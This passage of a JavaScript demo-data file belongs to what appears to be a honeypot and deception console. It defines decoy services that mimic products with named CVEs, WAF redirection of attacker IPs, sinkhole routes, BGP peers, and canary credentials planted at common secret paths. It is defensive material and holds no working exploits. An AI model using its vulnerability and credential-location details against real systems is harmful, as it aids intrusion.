    capabilities: ['pot.http', 'pot.https', 'pot.web-template', 'pot.ssh', 'pot.mysql', 'control.pot_receipt', 'response.block_ingress', 'response.capture_pcap'],
    pot_revision: 12,
    pot_applied_revision: 12,
    pot_sync_status: 'synced',
    pot_synced_at: isoAgo(45_000),
    dark_ip_revision: 0,
    dark_ip_applied_revision: 0,
    sense: { enabled: false, actual_status: 'disabled', detections: 0 },
    queued_events: 0,
    delivery: { rate: 12, ack_ms: 21, queued_bytes: 0, rejected: 0, write_failed: false, high: false, failures: 0, retry_after_ms: 0 },
    last_heartbeat_at: isoAgo(10_000),
    certificate_issued_at: isoAgo(6 * 86_400_000),
    certificate_expires_at: isoAhead(394 * 86_400_000),
    health: { state: 'healthy', reason: 'ok', observed_at: isoAgo(10_000), expires_at: isoAhead(80_000) },
  },
];

const nodeMap = new Map(nodes.map((n) => [n.id, n]));

const buildDemoEnvSchema = (title, version, server = '', tls = false, withCanary = false) => [
  { key: 'title', label: 'Portal Title', description: 'Displayed product or portal title in HTML pages and metadata.', type: 'text', default: title },
  { key: 'version', label: 'Reported Version', description: 'Simulated software version string exposed on version and health endpoints.', type: 'text', default: version },
  { key: 'server_header', label: 'Server Header', description: 'Optional HTTP Server response header override (sanitized, CRLF-safe).', type: 'text', default: server },
  { key: 'tls', label: 'Enable TLS', description: 'Wrap listener with node TLS certificates or configured tls_profile.', type: 'boolean', default: tls },
  { key: 'ai_defense', label: 'AI Probe Defense', description: 'Observe and rate-limit repeated LLM/agent discovery and prompt override probes.', type: 'boolean', default: false },
  ...(withCanary ? [
    { key: 'canary_host', label: 'Canary Target Host', description: 'Internal decoy host surfaced in KV, target discovery, or model metadata.', type: 'text', default: '' },
    { key: 'canary_username', label: 'Canary Account', description: 'Synthetic service account name embedded alongside canary_host.', type: 'text', default: '' },
    { key: 'canary_token', label: 'Canary Decoy Token', description: 'Synthetic decoy credential/token placeholder for canary bait verification.', type: 'text', default: '', secret: true },
  ] : []),
];

const potServices = [
  { code: 'ruoyi', name: '若依管理系统', category: 'OA系统', protocol: 'tcp', default_port: 9213, depth: '中交互', capability: 'pot.ruoyi', description: '内置高拟真 若依管理系统 Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'sangfor-vpn', name: '深信服 SSL VPN', category: '安全网关', protocol: 'tcp', default_port: 9091, depth: '中交互', capability: 'pot.sangfor-vpn', description: '内置高拟真 深信服 SSL VPN Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  {
    code: 'ollama',
    name: 'Ollama LLM API',
    category: 'AI大模型',
    protocol: 'tcp',
    default_port: 11434,
    depth: '中交互',
    capability: 'pot.ollama',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2024-37032 (Probllama path traversal / arbitrary model pull RCE)', '未授权模型列表枚举、模型拉取滥用与提示词注入探测'],
    env_schema: buildDemoEnvSchema('Ollama', '0.5.7', '', false, true),
    description: '企业级 AI 大模型推理服务仿真，捕获 /api/pull、/api/show 与提示词覆盖探测。',
  },
  {
    code: 'dify',
    name: 'Dify LLMOps 平台',
    category: 'AI大模型',
    protocol: 'tcp',
    default_port: 80,
    depth: '中交互',
    capability: 'pot.dify',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2024-10256 (LLMOps 初始化向导暴露与工作流 API 凭据捕获)'],
    env_schema: buildDemoEnvSchema('Dify', '0.14.2', 'gunicorn', false, false),
    description: 'Dify LLMOps 平台仿真，捕获控制台口令爆破与 Workflow API Key 窃取。',
  },
  {
    code: 'harbor',
    name: 'Harbor 镜像仓库',
    category: '云原生',
    protocol: 'tcp',
    default_port: 80,
    depth: '中交互',
    capability: 'pot.harbor',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2019-16097 (特权提升)', 'CVE-2022-31672 (项目枚举与 OCI 镜像仓库凭据捕获)'],
    env_schema: buildDemoEnvSchema('Harbor', 'v2.11.1', '', false, false),
    description: 'Harbor 私有容器镜像仓库仿真，捕获 OCI Registry 登录凭据与项目枚举探测。',
  },
  {
    code: 'vault',
    name: 'HashiCorp Vault',
    category: '云原生',
    protocol: 'tcp',
    default_port: 8200,
    depth: '中交互',
    capability: 'pot.vault',
    enterprise_persona: true,
    vulnerability_notes: ['X-Vault-Token / AppRole role_id & secret_id / Userpass 凭据捕获与 KVv2 枚举'],
    env_schema: buildDemoEnvSchema('Vault', '1.18.2', '', false, true),
    description: 'HashiCorp Vault 密钥管理控制面仿真，支持 KVv2 路径枚举与认证凭据捕获。',
  },
  {
    code: 'fortigate-sslvpn',
    name: 'FortiGate SSL-VPN',
    category: '安全产品',
    protocol: 'tcp',
    default_port: 443,
    depth: '中交互',
    capability: 'pot.fortigate-sslvpn',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2023-27997 (XORtigate 堆溢出探测)', 'CVE-2024-21762 (越界写探测)', 'CVE-2018-13379 (SSL-VPN 路径穿越与凭据捕获)'],
    env_schema: buildDemoEnvSchema('SSL-VPN Portal', '7.2.8', 'xxxxxxxx-xxxxx', true, false),
    description: 'FortiGate SSL-VPN 安全网关仿真，默认启用 TLS 证书并捕获 VPN 域认证凭据。',
  },
  {
    code: 'grafana',
    name: 'Grafana 监控看板',
    category: '可观测性',
    protocol: 'tcp',
    default_port: 3000,
    depth: '中交互',
    capability: 'pot.grafana',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2021-43798 (插件目录路径穿越)', 'CVE-2023-3128 (认证绕过与数据源凭据探测)'],
    env_schema: buildDemoEnvSchema('Grafana', '11.4.0', '', false, false),
    description: 'Grafana 可观测性平台仿真，捕获插件路径穿越探测与数据源凭据。',
  },
  {
    code: 'keycloak',
    name: 'Keycloak 统一身份认证',
    category: '身份认证',
    protocol: 'tcp',
    default_port: 8080,
    depth: '中交互',
    capability: 'pot.keycloak',
    enterprise_persona: true,
    vulnerability_notes: ['CVE-2023-6927 (管理控制台探测)', 'OIDC 发现端点枚举与 client_credentials 密钥窃取'],
    env_schema: buildDemoEnvSchema('Keycloak', '26.0.7', '', false, false),
    description: 'Keycloak IAM/SSO 身份认证仿真，捕获 OAuth2 client_secret 与管理口令尝试。',
  },
  { code: 'oa', name: 'OA 办公系统', category: 'OA系统', protocol: 'tcp', default_port: 8089, depth: '中交互', capability: 'pot.oa', description: '内置高拟真 OA 办公系统 Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'oa-tongda', name: '通达 OA', category: 'OA系统', protocol: 'tcp', default_port: 9099, depth: '中交互', capability: 'pot.oa-tongda', description: '内置高拟真 通达 OA Web 诱捕门户，完整还原真实响应头与多协议凭据捕获。' },
  { code: 'https', name: 'Web 门户 (HTTPS)', category: 'Web 服务', protocol: 'tcp', default_port: 443, depth: '中交互', capability: 'pot.https', description: '模拟企业门户与登录接口，支持探测防护与动态业务交互。' },
  { code: 'http', name: 'HTTP 应用服务', category: 'Web 服务', protocol: 'tcp', default_port: 80, depth: '中交互', capability: 'pot.http', description: '通用 HTTP 诱捕服务，支持 WAF 牵引接入与 HMAC 归因校验。' },
  { code: 'ssh', name: 'SSH 远程终端', category: '系统终端', protocol: 'tcp', default_port: 22, depth: '高交互', capability: 'pot.ssh', description: '支持凭据捕获与只读模拟终端会话。' },
  { code: 'mysql', name: 'MySQL 数据库', category: '数据库', protocol: 'tcp', default_port: 3306, depth: '中交互', capability: 'pot.mysql', description: '模拟 MySQL 认证与基础 SQL 查询响应。' },
  { code: 'redis', name: 'Redis 缓存服务', category: '数据库', protocol: 'tcp', default_port: 6379, depth: '中交互', capability: 'pot.redis', description: '模拟 Redis AUTH 与常见键值读取命令。' },
  { code: 'smb', name: 'SMB 文件共享', category: '文件与内网', protocol: 'tcp', default_port: 445, depth: '中交互', capability: 'pot.smb', description: '捕获内网横向移动与共享枚举探测。' },
  { code: 'modbus', name: 'Modbus TCP 网关', category: '工控协议', protocol: 'tcp', default_port: 502, depth: '低交互', capability: 'pot.modbus', description: '模拟 PLC 寄存器读写探测，适用于 OT 隔离区。' },
  { code: 'web-template', name: '自定义 Web 模板', category: 'Web 服务', protocol: 'tcp', default_port: 8080, depth: '中交互', capability: 'pot.web-template', description: '加载受限静态伪装模板并提供实时沙箱预览与热重载。' },
];

const pots = [
  {
    id: 'pot-web-dmz',
    name: '财务门户 HTTPS',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    service_code: 'https',
    service: { name: 'Web 门户 (HTTPS)', protocol: 'tcp', depth: '中交互' },
    port: 18443,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '192.0.2.12', scenario_group: '边界 Web 诱捕', ai_defense: true, ai_interaction: true, ai_chat: true, tls_profile: 'nginx-modern', server_header: 'nginx/1.24.0', stateful_sandbox: true },
  },
  {
    id: 'pot-sso-clone',
    name: '企业统一认证克隆门户',
    node_id: 'node-sandbox-06',
    node: nodeMap.get('node-sandbox-06'),
    service_code: 'web-template',
    service: { name: '自定义 Web 模板', protocol: 'tcp', depth: '中交互' },
    port: 8443,
    desired_status: 'running',
    actual_status: 'running',
    config: {
      bind: '172.16.8.30',
      scenario_group: '门户克隆演练',
      persona_id: 'linux-app-node',
      web_bundle_sha256: 'b4a91f38e9c10283746519283746519283746519283746519283746519283746',
      tls_profile: 'nginx-modern',
      stateful_sandbox: true,
    },
  },
  {
    id: 'pot-ssh-prod',
    name: 'SSH 堡垒机入口',
    node_id: 'node-mac-02',
    node: nodeMap.get('node-mac-02'),
    service_code: 'ssh',
    service: { name: 'SSH 远程终端', protocol: 'tcp', depth: '高交互' },
    port: 2222,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.21', scenario_group: '核心内网凭据诱饵', persona_id: 'linux-app-node', ai_terminal: true, ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5', stateful_sandbox: true },
  },
  {
    id: 'pot-mysql-prod',
    name: '核心业务 MySQL',
    node_id: 'node-mac-02',
    node: nodeMap.get('node-mac-02'),
    service_code: 'mysql',
    service: { name: 'MySQL 数据库', protocol: 'tcp', depth: '中交互' },
    port: 3306,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.22', scenario_group: '数据库独立会话', stateful_sandbox: true },
  },
  {
    id: 'pot-redis-prod',
    name: '缓存服务 Redis',
    node_id: 'node-win-03',
    node: nodeMap.get('node-win-03'),
    service_code: 'redis',
    service: { name: 'Redis 缓存服务', protocol: 'tcp', depth: '中交互' },
    port: 6379,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.23', scenario_group: '数据库独立会话' },
  },
  {
    id: 'pot-smb-darkip',
    name: '内网 SMB 共享',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    service_code: 'smb',
    service: { name: 'SMB 文件共享', protocol: 'tcp', depth: '中交互' },
    port: 445,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.4.200', scenario_group: '核心内网凭据诱饵' },
  },
  {
    id: 'pot-modbus-ot',
    name: 'OT Modbus 网关',
    node_id: 'node-ot-04',
    node: nodeMap.get('node-ot-04'),
    service_code: 'modbus',
    service: { name: 'Modbus TCP', protocol: 'tcp', depth: '低交互' },
    port: 502,
    desired_status: 'running',
    actual_status: 'running',
    config: { bind: '10.20.0.41', scenario_group: '工控协议隔离区', persona_id: 'industrial-plc-gateway' },
  },
];

const connectors = [
  {
    id: 'conn-openresty',
    name: 'DMZ-OpenResty',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    kind: 'openresty',
    sync_mode: 'dual',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['192.0.2.2/32', '203.0.113.2/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(18_000),
    last_pull_ip: '192.0.2.2',
    revision: 3,
  },
  {
    id: 'conn-safeline',
    name: 'Core-雷池 SafeLine',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    kind: 'safeline',
    sync_mode: 'push',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['10.20.0.10/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://10.20.4.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(42_000),
    last_pull_ip: '10.20.0.10',
    revision: 2,
  },
  {
    id: 'conn-nginx',
    name: 'Edge-Nginx Ingress',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    kind: 'nginx',
    sync_mode: 'pull',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['192.0.2.3/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    kill_switch: false,
    last_pull_at: isoAgo(30_000),
    last_pull_ip: '192.0.2.3',
    revision: 1,
  },
  {
    id: 'conn-envoy',
    name: 'VPC-East Envoy',
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    kind: 'envoy',
    sync_mode: 'dual',
    enabled: true,
    require_signature: true,
    trusted_proxy_cidrs: ['172.16.8.2/32'],
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://172.16.8.21:18443',
    kill_switch: false,
    last_pull_at: isoAgo(55_000),
    last_pull_ip: '172.16.8.2',
    revision: 2,
  },
];

const policies = [
  {
    id: 'pol-sqli',
    name: '高危 SQLi / RCE 自动牵引',
    enabled: true,
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    connector_id: 'conn-openresty',
    trigger_source: 'both',
    match_conditions: { min_severity: 'high', event_types: ['web.request'], rule_keys: ['rule-sqli-union'], waf_attack_types: ['sqli', 'rce'], threshold: 2, window_seconds: 120 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://192.0.2.12:18443',
    ttl_seconds: 3600,
    revision: 2,
  },
  {
    id: 'pol-safeline',
    name: '核心业务探测联动牵引',
    enabled: true,
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    connector_id: 'conn-safeline',
    trigger_source: 'waf_webhook',
    match_conditions: { min_severity: 'high', waf_attack_types: ['xss', 'ssrf'], threshold: 3, window_seconds: 60 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://10.20.4.12:18443',
    ttl_seconds: 7200,
    revision: 1,
  },
  {
    id: 'pol-envoy',
    name: '云网关异常 API 扫描牵引',
    enabled: true,
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    connector_id: 'conn-envoy',
    trigger_source: 'internal',
    match_conditions: { min_severity: 'medium', threshold: 5, window_seconds: 180 },
    target_pot_id: 'pot-web-dmz',
    target_upstream: 'https://172.16.8.21:18443',
    ttl_seconds: 1800,
    revision: 1,
  },
];

const wafLeases = [
  {
    id: 'lease-waf-01',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '203.0.113.55',
    connector_id: 'conn-openresty',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'DMZ-OpenResty',
    reason: 'SQL 注入与管理后台路径爆破',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(3240_000),
    hit_count: 47,
    revision: 1,
  },
  {
    id: 'lease-waf-02',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    attacker_ip: '198.51.100.88',
    connector_id: 'conn-safeline',
    target_upstream: 'https://10.20.4.12:18443',
    source_waf: 'Core-雷池 SafeLine',
    reason: 'SSRF 内网探测特征命中',
    status: 'active',
    ttl_seconds: 7200,
    expires_at: isoAhead(5940_000),
    hit_count: 23,
    revision: 1,
  },
  {
    id: 'lease-waf-03',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '203.0.113.104',
    connector_id: 'conn-nginx',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'Edge-Nginx Ingress',
    reason: '自动化漏洞扫描器指纹',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(2100_000),
    hit_count: 19,
    revision: 1,
  },
  {
    id: 'lease-waf-04',
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    attacker_ip: '198.51.100.42',
    connector_id: 'conn-envoy',
    target_upstream: 'https://172.16.8.21:18443',
    source_waf: 'VPC-East Envoy',
    reason: '未授权接口枚举与命令注入尝试',
    status: 'active',
    ttl_seconds: 1800,
    expires_at: isoAhead(1320_000),
    hit_count: 15,
    revision: 1,
  },
  {
    id: 'lease-waf-05',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    attacker_ip: '192.0.2.77',
    connector_id: 'conn-openresty',
    target_upstream: 'https://192.0.2.12:18443',
    source_waf: 'DMZ-OpenResty',
    reason: 'AI 代理接口探测限流联动',
    status: 'active',
    ttl_seconds: 3600,
    expires_at: isoAhead(2700_000),
    hit_count: 11,
    revision: 1,
  },
];

const darkDevices = [
  {
    id: 'dev-huawei-core',
    name: 'Core-S12700-Switch',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    vendor: 'huawei_vrp',
    mode: 'l3_sinkhole_route',
    enabled: true,
    connector_mode: 'manual',
    device_meta: { vrf: 'vrf-prod', ingress_interface: 'Vlanif120', policy_name: 'HONEYNET_PBR', route_table_id: 58900, rule_priority: 18900, route_tag: 58900 },
    revision: 1,
  },
  {
    id: 'dev-linux-gw',
    name: 'DMZ-Edge-Router',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    vendor: 'linux_pbr',
    mode: 'l3_pbr',
    enabled: true,
    connector_mode: 'webhook',
    device_meta: { vrf: 'vrf-dmz', ingress_interface: 'eth0', policy_name: 'HONEYNET_DMZ', route_table_id: 58910, rule_priority: 18910, route_tag: 58910 },
    revision: 1,
  },
];

const darkLeases = [
  {
    id: 'lease-dark-01',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    dark_ip: '10.20.4.200',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '10.20.4.12',
    interface_name: 'ens192',
    mode: 'l3_sinkhole_route',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    device_receipt_note: 'CHG-20261221-01 已在 Core-S12700 下发并校验',
    apply_digest: '7f8a9c12b4e50123456789abcdef0123456789abcdef0123456789abcdef1122',
    rollback_digest: '3c4d5e6f7a8b90123456789abcdef0123456789abcdef0123456789abcdef3344',
    revision: 2,
  },
  {
    id: 'lease-dark-02',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    dark_ip: '192.0.2.200',
    device_id: 'dev-linux-gw',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '192.0.2.12',
    interface_name: 'eth0',
    mode: 'l3_sinkhole_route',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    device_receipt_note: 'Webhook 自动联动下发成功',
    apply_digest: '9a1b2c3d4e5f0123456789abcdef0123456789abcdef0123456789abcdef5566',
    rollback_digest: '1e2f3a4b5c6d0123456789abcdef0123456789abcdef0123456789abcdef7788',
    revision: 1,
  },
  {
    id: 'lease-dark-03',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    dark_ip: '10.20.4.201',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-dmz-01',
    target_node_name: 'DMZ-Edge-01',
    next_hop_ip: '10.20.4.12',
    interface_name: 'ens192',
    mode: 'l3_pbr',
    status: 'active',
    node_applied_revision: 5,
    node_sync_status: 'synced',
    device_receipt_status: 'pending',
    apply_digest: '5e6f7a8b9c0d0123456789abcdef0123456789abcdef0123456789abcdef9900',
    rollback_digest: '8a9b0c1d2e3f0123456789abcdef0123456789abcdef0123456789abcdefaabb',
    revision: 1,
  },
  {
    id: 'lease-dark-04',
    network_domain_id: OT_DOMAIN_ID,
    network_domain_name: '工控隔离区 OT',
    dark_ip: '10.20.0.210',
    device_id: 'dev-huawei-core',
    target_node_id: 'node-ot-04',
    target_node_name: 'OT-Sensor-04',
    next_hop_ip: '10.20.0.41',
    interface_name: 'eth0',
    mode: 'l2_guarded_claim',
    status: 'active',
    node_applied_revision: 2,
    node_sync_status: 'synced',
    device_receipt_status: 'applied',
    apply_digest: 'c1d2e3f4a5b60123456789abcdef0123456789abcdef0123456789abcdefccdd',
    rollback_digest: 'd2e3f4a5b6c70123456789abcdef0123456789abcdef0123456789abcdefeeff',
    catch_all_ports: true,
    catch_all_banner: '220 ESMTP Service Ready',
    revision: 1,
  },
];

const bgpPeers = [
  {
    id: 'bgp-peer-dmz-01',
    name: 'core-rr-dmz-01',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    enabled: true,
    peer_ip: '192.0.2.254',
    peer_port: 179,
    peer_asn: 65000,
    local_asn: 65001,
    router_id: '192.0.2.10',
    next_hop_mode: 'node_ip',
    hold_time_seconds: 90,
    keepalive_seconds: 30,
    ebgp_multihop_ttl: 2,
    communities: ['65000:666'],
    local_pref: 200,
    has_md5_password: true,
    md5_password: '********',
    auto_announce_dark_ips: true,
    session_state: 'established',
    announced_count: 2,
    announced_prefixes: ['192.0.2.200/32', '192.0.2.201/32'],
    uptime_seconds: 8640,
    revision: 2,
  },
  {
    id: 'bgp-peer-prod-02',
    name: 'prod-rr-vlan120',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    enabled: true,
    peer_ip: '10.20.0.254',
    peer_port: 179,
    peer_asn: 65120,
    local_asn: 65001,
    router_id: '10.20.0.10',
    next_hop_mode: 'explicit',
    explicit_next_hop: '10.20.4.12',
    hold_time_seconds: 90,
    keepalive_seconds: 30,
    ebgp_multihop_ttl: 2,
    communities: ['65120:666'],
    local_pref: 250,
    has_md5_password: true,
    md5_password: '********',
    auto_announce_dark_ips: true,
    session_state: 'established',
    announced_count: 2,
    announced_prefixes: ['10.20.4.200/32', '10.20.0.210/32'],
    uptime_seconds: 4320,
    revision: 1,
  },
];

const canaryBreadcrumbs = [
  {
    id: 'bc-db-dmz-01',
    name: '财务备份数据库追踪凭据',
    network_domain_id: DMZ_DOMAIN_ID,
    network_domain_name: '互联网边界 DMZ',
    token_kind: 'db_password',
    template_format: 'db_profile',
    supports_docx: true,
    username: 'fin_ro_2026',
    token_value: '********',
    token_prefix: 'cny_db',
    token_sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
    source_node_id: 'node-dmz-01',
    source_node_name: 'DMZ-Edge-01',
    decoy_id: 'dec-1',
    decoy_name: '财务备份数据库凭据',
    deployed_path: '/Users/shared/.db-backup.env',
    target_pot_id: 'pot-mysql-prod',
    target_pot_name: '核心业务 MySQL',
    target_host: '10.20.0.22',
    target_port: 3306,
    status: 'triggered',
    hit_count: 3,
    first_triggered_at: isoAgo(16 * 60_000),
    last_triggered_at: isoAgo(4 * 60_000),
    last_attacker_ip: '203.0.113.55',
    last_event_id: 'evt-canary-01',
    revision: 2,
  },
  {
    id: 'bc-kube-prod-02',
    name: 'K8s 集群管理员只读令牌',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    token_kind: 'kube_token',
    template_format: 'kubeconfig',
    supports_docx: false,
    username: 'svc-kube-ro',
    token_value: '********',
    token_prefix: 'cny_kb',
    token_sha256: '4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a',
    source_node_id: 'node-mac-02',
    source_node_name: 'Mac-Bastion-02',
    decoy_id: 'dec-2',
    decoy_name: '核心运维堡垒机密钥文件',
    deployed_path: '/root/.kube/config',
    target_pot_id: 'pot-web-dmz',
    target_pot_name: '财务门户 HTTPS',
    target_host: '192.0.2.12',
    target_port: 18443,
    status: 'active',
    hit_count: 0,
    revision: 1,
  },
  {
    id: 'bc-aws-prod-03',
    name: '生产只读 AWS CLI 密钥对',
    network_domain_id: VPC_DOMAIN_ID,
    network_domain_name: '云上 VPC-East',
    token_kind: 'api_token',
    template_format: 'aws_credentials',
    supports_docx: true,
    username: 'aws-prod-readonly',
    token_value: '********',
    token_prefix: 'AKIA',
    token_sha256: '6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b',
    source_node_id: 'node-sandbox-06',
    source_node_name: 'Sandbox-Core-06',
    decoy_id: 'dec-4',
    decoy_name: '云存储对象配置令牌',
    deployed_path: '/root/.aws/credentials',
    target_pot_id: 'pot-web-dmz',
    target_pot_name: '财务门户 HTTPS',
    target_host: '172.16.8.30',
    target_port: 8443,
    status: 'active',
    hit_count: 0,
    revision: 1,
  },
];

const decoyTemplateCatalog = [
  { kind: 'env', category: 'endpoint_token', label: 'Production Environment (.env)', default_filename: '.env.production', description: 'Application environment file with database connection and API bearer token placeholders.', token_kind: 'api_token', supports_docx: false },
  { kind: 'ssh_config', category: 'endpoint_token', label: 'SSH Client Config & Keypair', default_filename: 'ssh_config', description: 'OpenSSH bastion client configuration paired with an optional companion Ed25519 private key decoy.', token_kind: 'ssh_key', supports_docx: false },
  { kind: 'git_credentials', category: 'endpoint_token', label: 'Git Credentials Store', default_filename: '.git-credentials', description: 'Plaintext Git credential helper entry carrying an HTTPS personal access token breadcrumb.', token_kind: 'git_pat', supports_docx: false },
  { kind: 'db_profile', category: 'endpoint_token', label: 'Database Connection Profile', default_filename: 'db_profile.ini', description: 'INI database client profile referencing a synthetic production host, account, and password.', token_kind: 'db_password', supports_docx: true },
  { kind: 'aws_credentials', category: 'cloud_cred', label: 'AWS CLI Credentials', default_filename: '.aws/credentials', description: 'INI credentials file with default and prod-readonly AWS access key, secret key, region, and endpoint.', token_kind: 'api_token', supports_docx: true },
  { kind: 'terraform_tfstate', category: 'cloud_cred', label: 'Terraform State (v4)', default_filename: 'terraform.tfstate', description: 'Minimal Terraform state v4 JSON referencing synthetic managed database and API secret outputs.', token_kind: 'db_password', supports_docx: true },
  { kind: 'kubeconfig', category: 'devops_config', label: 'Kubernetes Kubeconfig', default_filename: 'kubeconfig.yaml', description: 'Cluster context YAML containing a synthetic API server endpoint and service account bearer token.', token_kind: 'kube_token', supports_docx: false },
  { kind: 'docker_config', category: 'devops_config', label: 'Docker Registry Config', default_filename: '.docker/config.json', description: 'Docker CLI auth configuration JSON with base64-encoded credentials for a target canary registry.', token_kind: 'api_token', supports_docx: false },
  { kind: 'spring_application_yml', category: 'devops_config', label: 'Spring Boot Production Config', default_filename: 'application-prod.yml', description: 'Spring Boot YAML configuration containing datasource, Redis, Nacos, and JWT canary placeholders.', token_kind: 'db_password', supports_docx: false },
  { kind: 'npmrc', category: 'devops_config', label: 'npm Private Registry (.npmrc)', default_filename: '.npmrc', description: 'npm client configuration granting scoped access to a private registry via a canary _authToken.', token_kind: 'api_token', supports_docx: false },
  { kind: 'rdp_profile', category: 'breadcrumb', label: 'Remote Desktop Profile (.rdp)', default_filename: 'corp-jump.rdp', description: 'Windows Remote Desktop connection profile pointing at a monitored internal jump host.', token_kind: 'password', supports_docx: true },
  { kind: 'shell_history', category: 'breadcrumb', label: 'Operator Shell History (.bash_history)', default_filename: '.bash_history', description: 'Benign ops history entries invoking ssh, mysql, curl, and kubectl against canary hosts and tokens.', token_kind: 'password', supports_docx: false },
];

const scenarioBlueprints = [
  {
    id: 'ai-llm-ops-stack',
    name: 'AI 大模型推理与编排诱捕栈',
    category: 'AI/LLM',
    description: '模拟企业内部 AI 推理网关与 LLMOps 编排链路，捕获模型枚举、CVE-2024-37032/CVE-2025-3248 探测与 API Key 窃取。',
    supports_canary_wiring: true,
    components: [
      { service_code: 'dify', role_label: 'LLMOps 门户', default_port: 80, protocol: 'tcp' },
      { service_code: 'langflow', role_label: '工作流编排', default_port: 7860, protocol: 'tcp' },
      { service_code: 'ollama', role_label: '模型推理 API', default_port: 11434, protocol: 'tcp' },
      { service_code: 'vllm-gateway', role_label: 'OpenAI 网关', default_port: 8000, protocol: 'tcp' },
    ],
  },
  {
    id: 'cloud-native-control-plane',
    name: '云原生控制面与密钥中心集群',
    category: '云原生',
    description: '组合 Kubernetes API、etcd、HashiCorp Vault、Consul 与 Harbor 镜像仓库，联动内网追踪令牌识别横向渗透。',
    supports_canary_wiring: true,
    components: [
      { service_code: 'k8s-apiserver', role_label: '集群控制面', default_port: 6443, protocol: 'tcp' },
      { service_code: 'etcd', role_label: '键值存储', default_port: 2379, protocol: 'tcp' },
      { service_code: 'vault', role_label: '密钥中心', default_port: 8200, protocol: 'tcp' },
      { service_code: 'harbor', role_label: '镜像仓库', default_port: 80, protocol: 'tcp' },
      { service_code: 'consul', role_label: '服务发现', default_port: 8500, protocol: 'tcp' },
    ],
  },
  {
    id: 'devsecops-cicd-pipeline',
    name: 'DevSecOps 研发与制品供应链',
    category: 'DevSecOps',
    description: '还原代码托管、CI/CD 构建、代码审计与制品库拓扑，捕获 PAT/Token 凭据与构建执行器滥用行为。',
    supports_canary_wiring: true,
    components: [
      { service_code: 'gitlab', role_label: '代码仓库', default_port: 8088, protocol: 'tcp' },
      { service_code: 'jenkins', role_label: 'CI/CD 调度', default_port: 8080, protocol: 'tcp' },
      { service_code: 'sonarqube', role_label: '代码审计', default_port: 9000, protocol: 'tcp' },
      { service_code: 'nexus', role_label: '制品仓库', default_port: 8081, protocol: 'tcp' },
    ],
  },
  {
